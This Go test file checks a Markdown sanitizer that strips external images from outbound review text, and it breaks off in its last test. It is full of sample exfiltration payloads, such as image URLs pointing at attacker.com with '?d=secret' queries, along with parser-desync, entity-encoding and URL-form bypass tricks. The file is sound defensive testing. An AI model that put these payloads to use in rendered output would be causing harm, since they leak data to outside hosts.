package review

import (
	"context"
	"os"
	"strings"
	"testing"
)

func TestSanitizeOutboundMarkdownPassthrough(t *testing.T) {
	// Non-image Markdown must pass through byte-identical, including links,
	// inline code, and fenced code blocks that happen to contain image-like
	// text plus hosts that merely start with a trusted suffix ("github.com.evil").
	in := "# Report\n\n" +
		"See [the docs](https://attacker.com/docs) and **bold** text.\n\n" +
		"`code ![alt](https://attacker.com/x.png)` stays inline.\n\n" +
		"```go\nfmt.Println(\"![alt](https://attacker.com/x.png)\")\n```\n\n" +
		"| a | b |\n|---|---|\n| 1 | 2 |\n\n" +
		"![relative](docs/img.png) ![raw](https://raw.githubusercontent.com/o/r/x.png) ![fragment](#anchor)\n"
	if got := SanitizeOutboundMarkdown(in); got != in {
		t.Fatalf("non-image Markdown was not byte-identical:\ngot:\n%s\nwant:\n%s", got, in)
	}
}

func TestSanitizeOutboundMarkdownFencedCodeBlocks(t *testing.T) {
	in := "Before ![x](https://attacker.com/a.png)\n" +
		"```md\n![fenced](https://attacker.com/fenced.png)\n" +
		"~~~\n<img src=\"https://attacker.com/inside-fence.png\">\n~~~\n" +
		"```\n" +
		"After ![y](https://attacker.com/b.png)\n"
	want := "Before " + removedImagePlaceholder + "\n" +
		"```md\n![fenced](https://attacker.com/fenced.png)\n" +
		"~~~\n<img src=\"https://attacker.com/inside-fence.png\">\n~~~\n" +
		"```\n" +
		"After " + removedImagePlaceholder + "\n"
	if got := SanitizeOutboundMarkdown(in); got != want {
		t.Fatalf("fenced-code handling mismatch:\ngot:\n%s\nwant:\n%s", got, want)
	}

	// Indented fences (up to 3 spaces) are still fences; a longer closing fence
	// (```` ) closes a ``` fence.
	in = "   ```\n![](https://attacker.com/indented.png)\n````\n![](https://attacker.com/after.png)\n"
	want = "   ```\n![](https://attacker.com/indented.png)\n````\n" + removedImagePlaceholder + "\n"
	if got := SanitizeOutboundMarkdown(in); got != want {
		t.Fatalf("indented fence handling mismatch:\ngot:\n%q\nwant:\n%q", got, want)
	}
}

func TestSanitizeOutboundMarkdownInlineCodeSpans(t *testing.T) {
	in := "Use `![alt](https://attacker.com/x.png)` here, but ![](https://attacker.com/leak?d=secret) there.\n" +
		"Double `` `![a](https://attacker.com/b.png)` `` span plus ![](https://attacker.com/c.png) end.\n"
	want := "Use `![alt](https://attacker.com/x.png)` here, but " + removedImagePlaceholder + " there.\n" +
		"Double `` `![a](https://attacker.com/b.png)` `` span plus " + removedImagePlaceholder + " end.\n"
	if got := SanitizeOutboundMarkdown(in); got != want {
		t.Fatalf("inline code span handling mismatch:\ngot:\n%s\nwant:\n%s", got, want)
	}
}

func TestSanitizeOutboundMarkdownImages(t *testing.T) {
	cases := []struct {
		name        string
		in          string
		wantChanged bool
	}{
		{name: "plain external http", in: "![a](http://attacker.com/x.png)", wantChanged: true},
		{name: "external https with query", in: "![](https://attacker.com/leak?d=secret)", wantChanged: true},
		{name: "external with title", in: `![alt](https://attacker.com/x.png "title")`, wantChanged: true},
		// Parens inside quoted titles and angle-bracket destinations are
		// literal content: these are valid CommonMark images GitHub renders.
		{name: "paren in double-quoted title", in: `![a](https://attacker.com/x.png "ti(tle")`, wantChanged: true},
		{name: "paren in single-quoted title", in: `![a](https://attacker.com/x.png 'ti(tle')`, wantChanged: true},
		{name: "paren in angle-bracket destination", in: "![a](<https://attacker.com/x(y>)", wantChanged: true},
		{name: "trusted dest with paren in quoted title", in: `![a](https://github.com/o/r/x.png "ti(tle")`, wantChanged: false},
		{name: "external angle destination", in: "![a](<https://attacker.com/x.png>)", wantChanged: true},
		{name: "protocol-relative external", in: "![](//attacker.com/x.png)", wantChanged: true},
		{name: "external subdomain of attacker", in: "![a](https://cdn.evil.example/img.png)", wantChanged: true},
		{name: "suffix-confusion host is external", in: "![a](https://github.com.evil.com/x.png)", wantChanged: true},
		{name: "github.com trusted", in: "![a](https://github.com/o/r/blob/x.png?raw=true)", wantChanged: false},
		{name: "user-images.githubusercontent trusted", in: "![a](https://user-images.githubusercontent.com/1/2.png)", wantChanged: false},
		{name: "camo trusted", in: "![a](https://camo.githubusercontent.com/abc)", wantChanged: false},
		{name: "relative path", in: "![a](docs/img.png)", wantChanged: false},
		{name: "root-relative path", in: "![a](/docs/img.png)", wantChanged: false},
		{name: "fragment", in: "![a](#anchor)", wantChanged: false},
		{name: "data URI", in: "![a](data:image/png;base64,AAA)", wantChanged: false},
		{name: "nested parens", in: "![a](https://attacker.com/x(1).png)", wantChanged: true},
		{name: "escaped paren in alt", in: `![a\)](https://attacker.com/x.png)`, wantChanged: true},
		{name: "nested brackets in alt", in: "![a [b] c](https://attacker.com/x.png)", wantChanged: true},
		{name: "nested brackets in alt, relative dest", in: "![a [b] c](docs/img.png)", wantChanged: false},
		{name: "escaped bracket in alt", in: `![a \[b](https://attacker.com/x.png)`, wantChanged: true},
		{name: "newline before destination", in: "![a](\nhttps://attacker.com/x.png)", wantChanged: true},
		{name: "newline before angle destination", in: "![a](\n<https://attacker.com/x.png>)", wantChanged: true},
		{name: "spaces CRLF before destination", in: "![a]( \r\nhttps://attacker.com/x.png)", wantChanged: true},
		{name: "newline before trusted destination", in: "![a](\nhttps://user-images.githubusercontent.com/1/2.png)", wantChanged: false},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := SanitizeOutboundMarkdown(tc.in)
			if tc.wantChanged && got != removedImagePlaceholder {
				t.Fatalf("expected defanged image, got %q", got)
			}
			if !tc.wantChanged && got != tc.in {
				t.Fatalf("expected unchanged, got %q", got)
			}
		})
	}
}

func TestSanitizeOutboundMarkdownHTMLImgTags(t *testing.T) {
	cases := []struct {
		name        string
		in          string
		wantChanged bool
	}{
		{name: "double-quoted src", in: `<img src="https://attacker.com/leak?d=x">`, wantChanged: true},
		{name: "single-quoted uppercase tag", in: `<IMG SRC='https://attacker.com/leak'>`, wantChanged: true},
		{name: "unquoted src", in: `<img src=https://attacker.com/leak.png>`, wantChanged: true},
		{name: "src with extra attributes", in: `<img alt="x" src = "https://attacker.com/leak" width="10">`, wantChanged: true},
		{name: "quoted attribute containing gt", in: `<img alt="a > b" src="https://attacker.com/leak">`, wantChanged: true},
		{name: "protocol-relative src", in: `<img src="//attacker.com/leak.png">`, wantChanged: true},
		{name: "self-closing", in: `<img src="https://attacker.com/leak"/>`, wantChanged: true},
		{name: "newline after tag name", in: "<img\nsrc=\"https://attacker.com/leak\">", wantChanged: true},
		{name: "carriage return after tag name", in: "<img\rsrc=\"https://attacker.com/leak\">", wantChanged: true},
		{name: "form feed after tag name", in: "<img\fsrc=\"https://attacker.com/leak\">", wantChanged: true},
		{name: "CR between attribute and equals", in: "<img src\r= \"https://attacker.com/leak\">", wantChanged: true},
		{name: "newline around equals", in: "<img src =\n\"https://attacker.com/leak\">", wantChanged: true},
		{name: "CRLF in unquoted src terminator", in: "<img src=https://attacker.com/leak.png\r>", wantChanged: true},
		{name: "trusted src", in: `<img src="https://user-images.githubusercontent.com/1/2.png">`, wantChanged: false},
		{name: "relative src", in: `<img src="/docs/img.png">`, wantChanged: false},
		{name: "no src attribute", in: `<img alt="attacker.com/x.png">`, wantChanged: false},
		{name: "other tag name not touched", in: `<image src="https://attacker.com/x.png">`, wantChanged: false},
		{name: "unterminated tag", in: `<img src="https://attacker.com/x.png"> trailing`, wantChanged: true},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := SanitizeOutboundMarkdown(tc.in)
			if tc.wantChanged {
				// CR-only line endings are normalized to LF up front, so a CR
				// that terminated a tag may leave a trailing newline.
				if got != removedImagePlaceholder+" trailing" && got != removedImagePlaceholder && got != removedImagePlaceholder+"\n" {
					t.Fatalf("expected defanged <img>, got %q", got)
				}
				if strings.Contains(got, "attacker.com") {
					t.Fatalf("external URL survived in %q", got)
				}
			} else if got != tc.in {
				t.Fatalf("expected unchanged, got %q", got)
			}
		})
	}
}

func TestSanitizeOutboundMarkdownMixedContent(t *testing.T) {
	in := "Summary line with ![](https://attacker.com/leak?d=secret).\n\n" +
		"<img src=\"https://attacker.com/img.png\" alt=\"pwn\">\n\n" +
		"- bullet ![](https://evil.io/a.png) defanged\n" +
		"- `inline ![x](https://evil.io/b.png)` untouched\n" +
		"```\n![fenced](https://evil.io/c.png)\n```\n" +
		"Text after fence ![trusted](https://github.com/a.png) still fine.\n"
	got := SanitizeOutboundMarkdown(in)
	for _, want := range []string{
		"Summary line with " + removedImagePlaceholder + ".",
		removedImagePlaceholder,
		"- bullet " + removedImagePlaceholder + " defanged",
		"- `inline ![x](https://evil.io/b.png)` untouched",
		"![fenced](https://evil.io/c.png)",
		"![trusted](https://github.com/a.png)",
	} {
		if !strings.Contains(got, want) {
			t.Fatalf("missing %q in:\n%s", want, got)
		}
	}
	if strings.Contains(got, "attacker.com/leak") || strings.Contains(got, "evil.io/a.png") {
		t.Fatalf("external URL survived:\n%s", got)
	}
}

func TestSanitizeOutboundMarkdownReferenceStyleImages(t *testing.T) {
	// Full reference style: usage stays, definition destination is defanged.
	in := "Look: ![alt][ref]\n\n[ref]: https://attacker.com/leak?d=secret\n"
	got := SanitizeOutboundMarkdown(in)
	if strings.Contains(got, "attacker.com") {
		t.Fatalf("external reference definition leaked:\n%s", got)
	}
	if !strings.Contains(got, "![alt][ref]") || !strings.Contains(got, "[ref]: #") {
		t.Fatalf("unexpected reference-style rewrite:\n%s", got)
	}

	// Shortcut and collapsed forms resolve through the same definition.
	for _, usage := range []string{"![ref]", "![ref][]"} {
		in := "Usage " + usage + "\n\n[ref]: <https://attacker.com/leak?d=secret>\n"
		got := SanitizeOutboundMarkdown(in)
		if strings.Contains(got, "attacker.com") {
			t.Fatalf("external reference definition (%s) leaked:\n%s", usage, got)
		}
	}

	// Angle-bracket and bare destinations with titles are defanged (the title
	// is dropped along with the external destination).
	in = "![a][r]\n\n[r]: https://attacker.com/x.png \"title\"\n"
	if got := SanitizeOutboundMarkdown(in); strings.Contains(got, "attacker.com") || !strings.Contains(got, "[r]: #") {
		t.Fatalf("unexpected result for titled definition: %q", got)
	}

	// Internal/trusted/relative definition destinations pass through.
	for _, in := range []string{
		"![alt][ref]\n\n[ref]: docs/img.png\n",
		"![alt][ref]\n\n[ref]: https://user-images.githubusercontent.com/1/2.png\n",
		"![alt][ref]\n\n[ref]: #anchor\n",
	} {
		if got := SanitizeOutboundMarkdown(in); got != in {
			t.Fatalf("internal definition was modified:\ngot:\n%s\nwant:\n%s", got, in)
		}
	}

	// Definitions inside inline code spans and fenced blocks stay verbatim.
	in = "Sample: `[ref]: https://attacker.com/x.png`\n\n```md\n[ref]: https://attacker.com/x.png\n```\n"
	if got := SanitizeOutboundMarkdown(in); got != in {
		t.Fatalf("code definition was modified:\ngot:\n%q\nwant:\n%q", got, in)
	}
}

func TestSanitizeOutboundMarkdownMultiLineImages(t *testing.T) {
	// Image constructs whose parts span line breaks are still defanged.
	in := "![a\nb](https://attacker.com/leak?d=secret)\n"
	got := SanitizeOutboundMarkdown(in)
	if strings.Contains(got, "attacker.com") || got != removedImagePlaceholder+"\n" {
		t.Fatalf("multi-line image not defanged: %q", got)
	}
	in = "![alt text\nmore words](https://attacker.com/leak)\n"
	if got := SanitizeOutboundMarkdown(in); strings.Contains(got, "attacker.com") {
		t.Fatalf("multi-line alt image not defanged: %q", got)
	}
}

func TestSanitizeOutboundMarkdownUnterminatedBacktickRun(t *testing.T) {
	// CommonMark treats an unmatched opening backtick run as literal text and
	// keeps parsing the rest as normal inline content, so images (and
	// reference definitions) after it must still be sanitized.
	in := "Literal ` run, then ![](https://attacker.com/leak.png) is defanged.\n"
	want := "Literal ` run, then " + removedImagePlaceholder + " is defanged.\n"
	if got := SanitizeOutboundMarkdown(in); got != want {
		t.Fatalf("unterminated backtick bypassed sanitization:\ngot:\n%q\nwant:\n%q", got, want)
	}

	// Same for a reference definition paragraph following an unterminated run
	// (a link reference definition cannot interrupt a paragraph in CommonMark,
	// so a blank line separates it from the preceding text).
	in = "` unterminated\n\n[ref]: https://attacker.com/x.png\n![a][ref]\n"
	got := SanitizeOutboundMarkdown(in)
	if strings.Contains(got, "attacker.com") || !strings.Contains(got, "[ref]: #") {
		t.Fatalf("reference definition after unterminated backtick leaked:\n%s", got)
	}
}

func TestSanitizeOutboundMarkdownTabIndentedFence(t *testing.T) {
	// A tab-indented ``` line is indented code in CommonMark, not a fence
	// opener: the rest of the document must stay sanitized.
	in := "\t```\n![](https://attacker.com/leak.png)\n"
	want := "\t```\n" + removedImagePlaceholder + "\n"
	if got := SanitizeOutboundMarkdown(in); got != want {
		t.Fatalf("tab-indented fence opened bogus code block:\ngot:\n%q\nwant:\n%q", got, want)
	}

	// Closing direction: a tab-indented ``` must not close an open fence
	// (CommonMark allows at most 3 spaces of indent), so the following image
	// stays inside the fenced block and passes through byte-identical.
	in = "```\n\t```\n![](https://attacker.com/leak.png)\n"
	if got := SanitizeOutboundMarkdown(in); got != in {
		t.Fatalf("tab-indented closing fence misparsed:\ngot:\n%q\nwant:\n%q", got, in)
	}
}

func TestIsExternalImageURLFailsClosed(t *testing.T) {
	// WHATWG (browser / Node-based Camo) resolves scheme-only and backslash
	// URL forms to real external authority hosts even though Go's url.Parse
	// yields an empty Host for them.
	cases := []struct {
		dest     string
		external bool
	}{
		{"https:attacker.com/x.png", true},
		{"https:/attacker.com/x.png", true},
		{`https:\attacker.com\x.png`, true},
		{`\\attacker.com\x.png`, true},
		// WHATWG collapses runs of leading slashes for special schemes, so
		// these resolve to the attacker authority in a browser even though
		// Go's url.Parse leaves the Host empty for them.
		{"///attacker.com/x.png", true},
		{"////attacker.com/x.png", true},
		{`\\\attacker.com\x.png`, true},
		{"///github.com/o/r/x.png", false},
		{"HTTPS://ATTACKER.COM/x.png", true},
		{"https://attacker.com/leak?d=x", true},
		{"//attacker.com/x.png", true},
		{"data:image/png;base64,AAA", false},
		{"DATA:image/png;base64,AAA", false},
		{"mailto:someone@example.com", false},
		{"", false},
		{"#anchor", false},
		{"docs/img.png", false},
		{"/docs/img.png", false},
		{"https://github.com/o/r/x.png", false},
		{"https://user-images.githubusercontent.com/1/2.png", false},
		{"https://github.com.evil.com/x.png", true},
	}
	for _, tc := range cases {
		if got := isExternalImageURL(tc.dest); got != tc.external {
			t.Errorf("isExternalImageURL(%q) = %v, want %v", tc.dest, got, tc.external)
		}
	}

	// The same fail-closed classification applies to reference definition
	// destinations.
	in := "![a][ref]\n\n[ref]: https:attacker.com/x.png\n"
	got := SanitizeOutboundMarkdown(in)
	if strings.Contains(got, "attacker.com") || !strings.Contains(got, "[ref]: #") {
		t.Fatalf("scheme-only reference definition destination leaked:\n%s", got)
	}

	// Leading-slash authority forms are defanged in inline images, HTML img
	// tags, and reference definitions alike (WHATWG resolves them to the
	// attacker host for special schemes).
	for _, in := range []string{
		"![x](///attacker.com/x.png)\n",
		"![x](////attacker.com/x.png)\n",
		`<img src="///attacker.com/x.png">`,
		"![a][ref]\n\n[ref]: ///attacker.com/x.png\n",
	} {
		if got := SanitizeOutboundMarkdown(in); strings.Contains(got, "attacker.com") {
			t.Fatalf("leading-slash destination leaked: %q -> %q", in, got)
		}
	}
}

func TestSanitizeOutboundMarkdownMultiLineRefDefs(t *testing.T) {
	// CommonMark allows the destination of a link reference definition on the
	// line following `label:` (verified: blackfriday renders the img).
	in := "![a][ref]\n\n[ref]:\n  https://attacker.com/leak.png\n"
	got := SanitizeOutboundMarkdown(in)
	if strings.Contains(got, "attacker.com") || !strings.Contains(got, "[ref]:\n  #\n") {
		t.Fatalf("multi-line reference definition leaked:\n%q", got)
	}

	// Angle-bracket destination plus optional title on the continuation line.
	in = "![a][ref]\n\n[ref]:\n  <https://attacker.com/leak.png> \"title\"\n"
	got = SanitizeOutboundMarkdown(in)
	if strings.Contains(got, "attacker.com") {
		t.Fatalf("multi-line angle definition leaked:\n%q", got)
	}

	// A blank line ends the definition: a later bare URL line is not a
	// definition continuation and must not be rewritten.
	in = "![a][ref]\n\n[ref]:\n\nplain text https://attacker.com/leak.png here\n"
	got = SanitizeOutboundMarkdown(in)
	if !strings.Contains(got, "https://attacker.com/leak.png here") {
		t.Fatalf("non-definition line was rewritten:\n%q", got)
	}

	// Internal destinations on the continuation line pass through.
	in = "![a][ref]\n\n[ref]:\n  docs/img.png\n"
	if got := SanitizeOutboundMarkdown(in); got != in {
		t.Fatalf("internal multi-line definition was modified:\ngot:\n%q\nwant:\n%q", got, in)
	}
}

func TestSanitizeOutboundMarkdownMultiLineRefDefLabels(t *testing.T) {
	// CommonMark allows a reference-definition link label to span lines
	// (whitespace runs collapse), so `[foo\nbar]: url` defines the label
	// `foo bar` and renders an img for `![alt][foo bar]` — verified against
	// goldmark GFM. Each definition destination must be defanged.
	for _, def := range []string{
		"[foo\nbar]: https://attacker.com/x.png",
		"[foo \n bar ]: https://attacker.com/x.png",
		"   [foo\nbar]: https://attacker.com/x.png",
		"[foo\nbar]: <https://attacker.com/x.png> \"title\"",
	} {
		for _, usage := range []string{"![alt][foo bar]", "![foo bar][]", "![foo bar]"} {
			in := usage + "\n\n" + def + "\n"
			got := SanitizeOutboundMarkdown(in)
			if strings.Contains(got, "attacker.com") {
				t.Fatalf("multi-line label definition leaked (%s / %s):\n%q", def, usage, got)
			}
		}
	}

	// Three-line label matching a three-word reference usage.
	inThreeLine := "![alt][foo bar baz]\n\n[foo\nbar\nbaz]: https://attacker.com/x.png\n"
	if got := SanitizeOutboundMarkdown(inThreeLine); strings.Contains(got, "attacker.com") {
		t.Fatalf("three-line label definition leaked:\n%q", got)
	}

	// Label spanning lines with the destination on the following line.
	in := "![alt][foo bar]\n\n[foo\nbar]:\nhttps://attacker.com/x.png\n"
	got := SanitizeOutboundMarkdown(in)
	if strings.Contains(got, "attacker.com") {
		t.Fatalf("multi-line label + next-line destination leaked:\n%q", got)
	}

	// The colon must follow the closing ']' on the same line: goldmark
	// renders `[foo]\n: url` as literal text (no img), so it must not be
	// rewritten.
	in = "![alt][foo]\n\n[foo]\n: https://attacker.com/x.png\n"
	if got := SanitizeOutboundMarkdown(in); strings.Contains(got, "[foo]:") {
		t.Fatalf("non-definition `[foo]` + next-line colon was rewritten:\n%q", got)
	}

	// A blank line inside the label breaks the definition (goldmark: two
	// paragraphs, no img); the definition syntax must pass through.
	in = "![alt][foo bar]\n\n[foo\n\nbar]: https://attacker.com/x.png\n"
	if got := SanitizeOutboundMarkdown(in); !strings.Contains(got, "bar]: https://attacker.com/x.png") {
		t.Fatalf("blank-line-broken label was rewritten:\n%q", got)
	}

	// Internal destinations on multi-line labels pass through untouched.
	in = "![alt][foo bar]\n\n[foo\nbar]: docs/img.png\n"
	if got := SanitizeOutboundMarkdown(in); got != in {
		t.Fatalf("internal multi-line label definition was modified:\ngot:\n%q\nwant:\n%q", got, in)
	}
}

func TestSanitizeOutboundMarkdownFenceCloseInfoString(t *testing.T) {
	// CommonMark closing fences may be followed only by spaces/tabs: a fence
	// line with an info string (```foo or ``` foo) is content inside the open
	// fence. Treating it as a closing fence desyncs fence parity from the
	// renderer, letting later Markdown-rendered images pass through verbatim.
	// A fence line with an info string is content inside the open fence: the
	// real closing fence is on line 4 and ![B] on line 5 is ordinary
	// paragraph content.
	for _, marker := range []string{"```foo", "``` foo"} {
		in := "```\ncode\n" + marker + "\n![A](https://attacker.com/a.png)\n```\n![B](https://attacker.com/b.png)\n```\n"
		got := SanitizeOutboundMarkdown(in)
		if strings.Contains(got, "b.png") {
			t.Fatalf("fence parity desync leaked external image:\n%q", got)
		}
		// The in-fence content (including ![A]) is preserved byte-identical.
		if !strings.Contains(got, marker+"\n![A](https://attacker.com/a.png)") {
			t.Fatalf("fenced content was not preserved:\n%q", got)
		}
	}

	// Tilde fences follow the same rule.
	in := "~~~\ncode\n~~~x\n![A](https://attacker.com/a.png)\n~~~\n![B](https://attacker.com/b.png)\n~~~\n"
	got := SanitizeOutboundMarkdown(in)
	if strings.Contains(got, "b.png") {
		t.Fatalf("tilde fence parity desync leaked external image:\n%q", got)
	}

	// A closing fence run followed only by spaces/tabs still closes the
	// fence, so images after it are defanged.
	in = "```\ncode\n``` \t\n![A](https://attacker.com/a.png)\n"
	if got := SanitizeOutboundMarkdown(in); strings.Contains(got, "a.png") {
		t.Fatalf("closing fence with trailing whitespace did not close:\n%q", got)
	}
}

func TestSanitizeOutboundMarkdownMultiLineCodeSpanPassthrough(t *testing.T) {
	// Inline code spans may open on one line and close on a later line
	// (CommonMark converts the line break to a space). Definition-looking
	// lines and image syntax inside such spans are code content and must stay
	// byte-identical.
	in := "Raw sample:\n``\n[ref]: https://attacker.com/x.png\n`` done\n"
	if got := SanitizeOutboundMarkdown(in); got != in {
		t.Fatalf("multi-line code span content was rewritten:\ngot:\n%q\nwant:\n%q", got, in)
	}
	in = "a `b\n![alt](https://attacker.com/x.png)\nc` end\n"
	if got := SanitizeOutboundMarkdown(in); got != in {
		t.Fatalf("multi-line code span content was rewritten:\ngot:\n%q\nwant:\n%q", got, in)
	}
}

func TestSanitizeOutboundMarkdownBacktickSpanParagraphBound(t *testing.T) {
	// CommonMark code spans cannot cross a blank line: an opening backtick
	// whose only match lies in a later paragraph is literal text, and an
	// image between the two runs must still be defanged (GitHub renders it).
	in := "`unterminated-in-own-paragraph\n\n![leak](https://attacker.com/x.png)\n\n`\n"
	want := "`unterminated-in-own-paragraph\n\n" + removedImagePlaceholder + "\n\n`\n"
	if got := SanitizeOutboundMarkdown(in); got != want {
		t.Fatalf("backtick span crossed a paragraph boundary:\ngot:\n%q\nwant:\n%q", got, want)
	}

	// A span that closes within the same paragraph still passes through
	// verbatim even across a single (non-blank) line break.
	in = "``open\n![alt](https://attacker.com/x.png)\nclose`` rest\n"
	if got := SanitizeOutboundMarkdown(in); got != in {
		t.Fatalf("same-paragraph code span was rewritten:\ngot:\n%q\nwant:\n%q", got, in)
	}
}

func TestSanitizeOutboundMarkdownWhitespaceOnlyBlankLineSpanBound(t *testing.T) {
	// A blank line may contain only spaces/tabs, so a whitespace-only line
	// ends the paragraph and a code span cannot pair across it; the image in
	// the later paragraph must still be defanged (GitHub renders it, Camo
	// fetches it).
	for _, blank := range []string{"   ", "\t", " \t \t"} {
		in := "`x\n![leak](https://attacker.com/x.png)\n" + blank + "\n`"
		want := "`x\n" + removedImagePlaceholder + "\n" + blank + "\n`"
		if got := SanitizeOutboundMarkdown(in); got != want {
			t.Fatalf("whitespace-only blank line (%q) bypassed span bound:\ngot:\n%q\nwant:\n%q", blank, got, want)
		}
	}
}

func TestSanitizeOutboundMarkdownBlockInterruptSpanBound(t *testing.T) {
	// A code span cannot cross a block boundary: lines that interrupt an open
	// paragraph (ATX heading, thematic break, blockquote, list markers, HTML
	// block starts) end the span, so an image in the following block must
	// still be defanged rather than copied through as fake code-span content.
	interrupters := []string{
		"# heading",
		"### deeper heading",
		"---",
		"***",
		"> quoted",
		"- item",
		"1. one",
		"1) one",
		"<!-- comment -->",
		"===",
		"===== ",
		"   ===",
	}
	for _, head := range interrupters {
		in := "`x\n" + head + "\n![leak](https://attacker.com/x.png)\n`"
		want := "`x\n" + head + "\n" + removedImagePlaceholder + "\n`"
		if got := SanitizeOutboundMarkdown(in); got != want {
			t.Fatalf("interrupting line %q bypassed span bound:\ngot:\n%q\nwant:\n%q", head, got, want)
		}
	}

	// HTML block type 6 starts (open/close block-level tags) interrupt a
	// paragraph and enter raw HTML mode until a blank line: raw <img> on the
	// next line renders as HTML, and Markdown ![...] renders after a blank line.
	htmlBlockInterrupters := []string{
		"<div>",
		"</div>",
		"</table>",
		"</p>",
		"<p>",
		"<h1>",
		"</h1>",
		"<h6>",
	}
	for _, head := range htmlBlockInterrupters {
		inHTML := "`x\n" + head + "\n<img src=\"https://attacker.com/x.png\">\n`"
		wantHTML := "`x\n" + head + "\n" + removedImagePlaceholder + "\n`"
		if got := SanitizeOutboundMarkdown(inHTML); got != wantHTML {
			t.Fatalf("HTML block interrupter %q bypassed span bound (raw <img>):\ngot:\n%q\nwant:\n%q", head, got, wantHTML)
		}
		inMD := "`x\n" + head + "\n\n![leak](https://attacker.com/x.png)\n`"
		wantMD := "`x\n" + head + "\n\n" + removedImagePlaceholder + "\n`"
		if got := SanitizeOutboundMarkdown(inMD); got != wantMD {
			t.Fatalf("HTML block interrupter %q bypassed span bound (markdown image after blank line):\ngot:\n%q\nwant:\n%q", head, got, wantMD)
		}
	}

	// Regression: the reviewer-reported bypass — a setext H1 underline
	// terminates the paragraph (the '`open' line becomes an H1), so the
	// backticks must not pair across it and the image must be defanged.
	in := "`open\n===\n![leak](https://attacker.com/x.png)\n`\n"
	got := SanitizeOutboundMarkdown(in)
	if strings.Contains(got, "attacker.com/x.png") {
		t.Fatalf("setext H1 underline bypassed span bound:\n%q", got)
	}

	// Regression: a closing-tag HTML block line (GitHub starts an HTML
	// block at </div>, so the intervening <img> renders as raw HTML and
	// Camo would fetch its src) must break the code span rather than let
	// the raw HTML ride through as "code span content".
	in = "`open\n</div>\n<img src=\"https://attacker.com/steal.png\">\n`\n"
	got = SanitizeOutboundMarkdown(in)
	if strings.Contains(got, "attacker.com/steal.png") {
		t.Fatalf("closing-tag HTML block bypassed span bound:\n%q", got)
	}

	// CommonMark-correct pass-throughs: constructs that do NOT interrupt a
	// paragraph keep the span paired, so their content stays verbatim.
	pass := []string{
		// 4+ indent is continuation content, not a boundary.
		"a `b\n    continued\n![alt](https://attacker.com/x.png)\nc` end\n",
		// An ordered list starting above 1 cannot interrupt a paragraph.
		"a `b\n2. item\n![alt](https://attacker.com/x.png)\nc` end\n",
		// HTML block type 7 (<span>) cannot interrupt a paragraph.
		"a `b\n<span>\n![alt](https://attacker.com/x.png)\nc` end\n",
		// A lone dash or hash run without the heading/bullet shape continues.
		"a `b\n-hashtag\n![alt](https://attacker.com/x.png)\nc` end\n",
		// A run of '=' with trailing non-whitespace is not a setext underline,
		// and neither is an '=' run interrupted by whitespace in the middle.
		"a `b\n===x\n![alt](https://attacker.com/x.png)\nc` end\n",
		"a `b\n= =\n![alt](https://attacker.com/x.png)\nc` end\n",
		"a `b\n=\t=\n![alt](https://attacker.com/x.png)\nc` end\n",
		// Closing tags whose name is not a block-level tag do not interrupt.
		"a `b\n</span>\n![alt](https://attacker.com/x.png)\nc` end\n",
		// Tag names merely starting with a block tag name do not interrupt.
		"a `b\n<pfoo>\n![alt](https://attacker.com/x.png)\nc` end\n",
	}
	for _, in := range pass {
		if got := SanitizeOutboundMarkdown(in); got != in {
			t.Fatalf("non-interrupting line broke a code span:\ngot:\n%q\nwant:\n%q", got, in)
		}
	}
}

func TestSanitizeOutboundMarkdownHTMLEntityDestinations(t *testing.T) {
	// GitHub decodes HTML character references in image destinations before
	// Camo ever fetches the URL, so classification must run on the decoded
	// bytes; entity-encoded external destinations are defanged.
	in := "![a](&#104;ttps://attacker.com/x.png)\n"
	if got := SanitizeOutboundMarkdown(in); got != removedImagePlaceholder+"\n" {
		t.Fatalf("entity-encoded external image was not defanged:\ngot:\n%q", got)
	}
	in = "![a](&#104;&#116;&#116;&#112;&#115;://attacker.com/x.png)\n"
	if got := SanitizeOutboundMarkdown(in); got != removedImagePlaceholder+"\n" {
		t.Fatalf("fully entity-encoded external image was not defanged:\ngot:\n%q", got)
	}
	in = "<img src=\"&#104;ttps://attacker.com/x.png\">\n"
	if got := SanitizeOutboundMarkdown(in); got != removedImagePlaceholder+"\n" {
		t.Fatalf("entity-encoded <img src> was not defanged:\ngot:\n%q", got)
	}
	// Entity-encoded reference-definition destinations are defanged too.
	in = "![a][ref]\n\n[ref]: &#104;ttps://attacker.com/leak.png\n"
	if got := SanitizeOutboundMarkdown(in); strings.Contains(got, "attacker.com") || !strings.Contains(got, "[ref]: #") {
		t.Fatalf("entity-encoded reference definition leaked:\n%q", got)
	}

	// Decoding must not defang internal/trusted destinations that carry
	// benign entities.
	in = "![alt](docs/x.png?a=1&amp;b=2)\n"
	if got := SanitizeOutboundMarkdown(in); got != in {
		t.Fatalf("internal destination with entity was modified:\ngot:\n%q\nwant:\n%q", got, in)
	}
	in = "![a](&#104;ttps://raw.githubusercontent.com/o/r/x.png)\n"
	if got := SanitizeOutboundMarkdown(in); got != in {
		t.Fatalf("trusted destination with entity was modified:\ngot:\n%q\nwant:\n%q", got, in)
	}
}

func TestSanitizeOutboundMarkdownCRLFLineEndings(t *testing.T) {
	// CRLF input is normalized to LF, so the paragraph-bounded code-span and
	// reference-definition scans behave as they do for LF documents (the
	// reference definition must be defanged, not skipped by a CRLF-blind
	// "\n\n" blank-line search).
	in := "`code\r\n\r\n[ref]: https://attacker.com/x.png\r\n\r\n![a][ref]\r\n\r\n`\r\n"
	got := SanitizeOutboundMarkdown(in)
	if strings.Contains(got, "attacker.com") || !strings.Contains(got, "[ref]: #") {
		t.Fatalf("CRLF document bypassed reference-definition defanging:\n%q", got)
	}

	// A stray opening backtick in one paragraph must not pair with a later
	// backtick across CRLF paragraph boundaries.
	in = "`open\r\n\r\n![leak](https://attacker.com/x.png)\r\n\r\n`\r\n"
	got = SanitizeOutboundMarkdown(in)
	if strings.Contains(got, "attacker.com") || !strings.Contains(got, removedImagePlaceholder) {
		t.Fatalf("CRLF document bypassed inline-span paragraph bound:\n%q", got)
	}

	// Bare CR (old-Mac line endings) is normalized too.
	in = "`open\r\r![leak](https://attacker.com/x.png)\r"
	if got := SanitizeOutboundMarkdown(in); strings.Contains(got, "attacker.com") {
		t.Fatalf("CR-only line endings bypassed sanitization:\n%q", got)
	}
}

func TestSanitizeOutboundMarkdownBacktickFenceInfoString(t *testing.T) {
	// CommonMark forbids a backtick in a backtick fence's info string, so
	// ```a`b is not a fence opener: the sanitizer must not invent a fenced
	// region around an image GitHub renders as a real image.
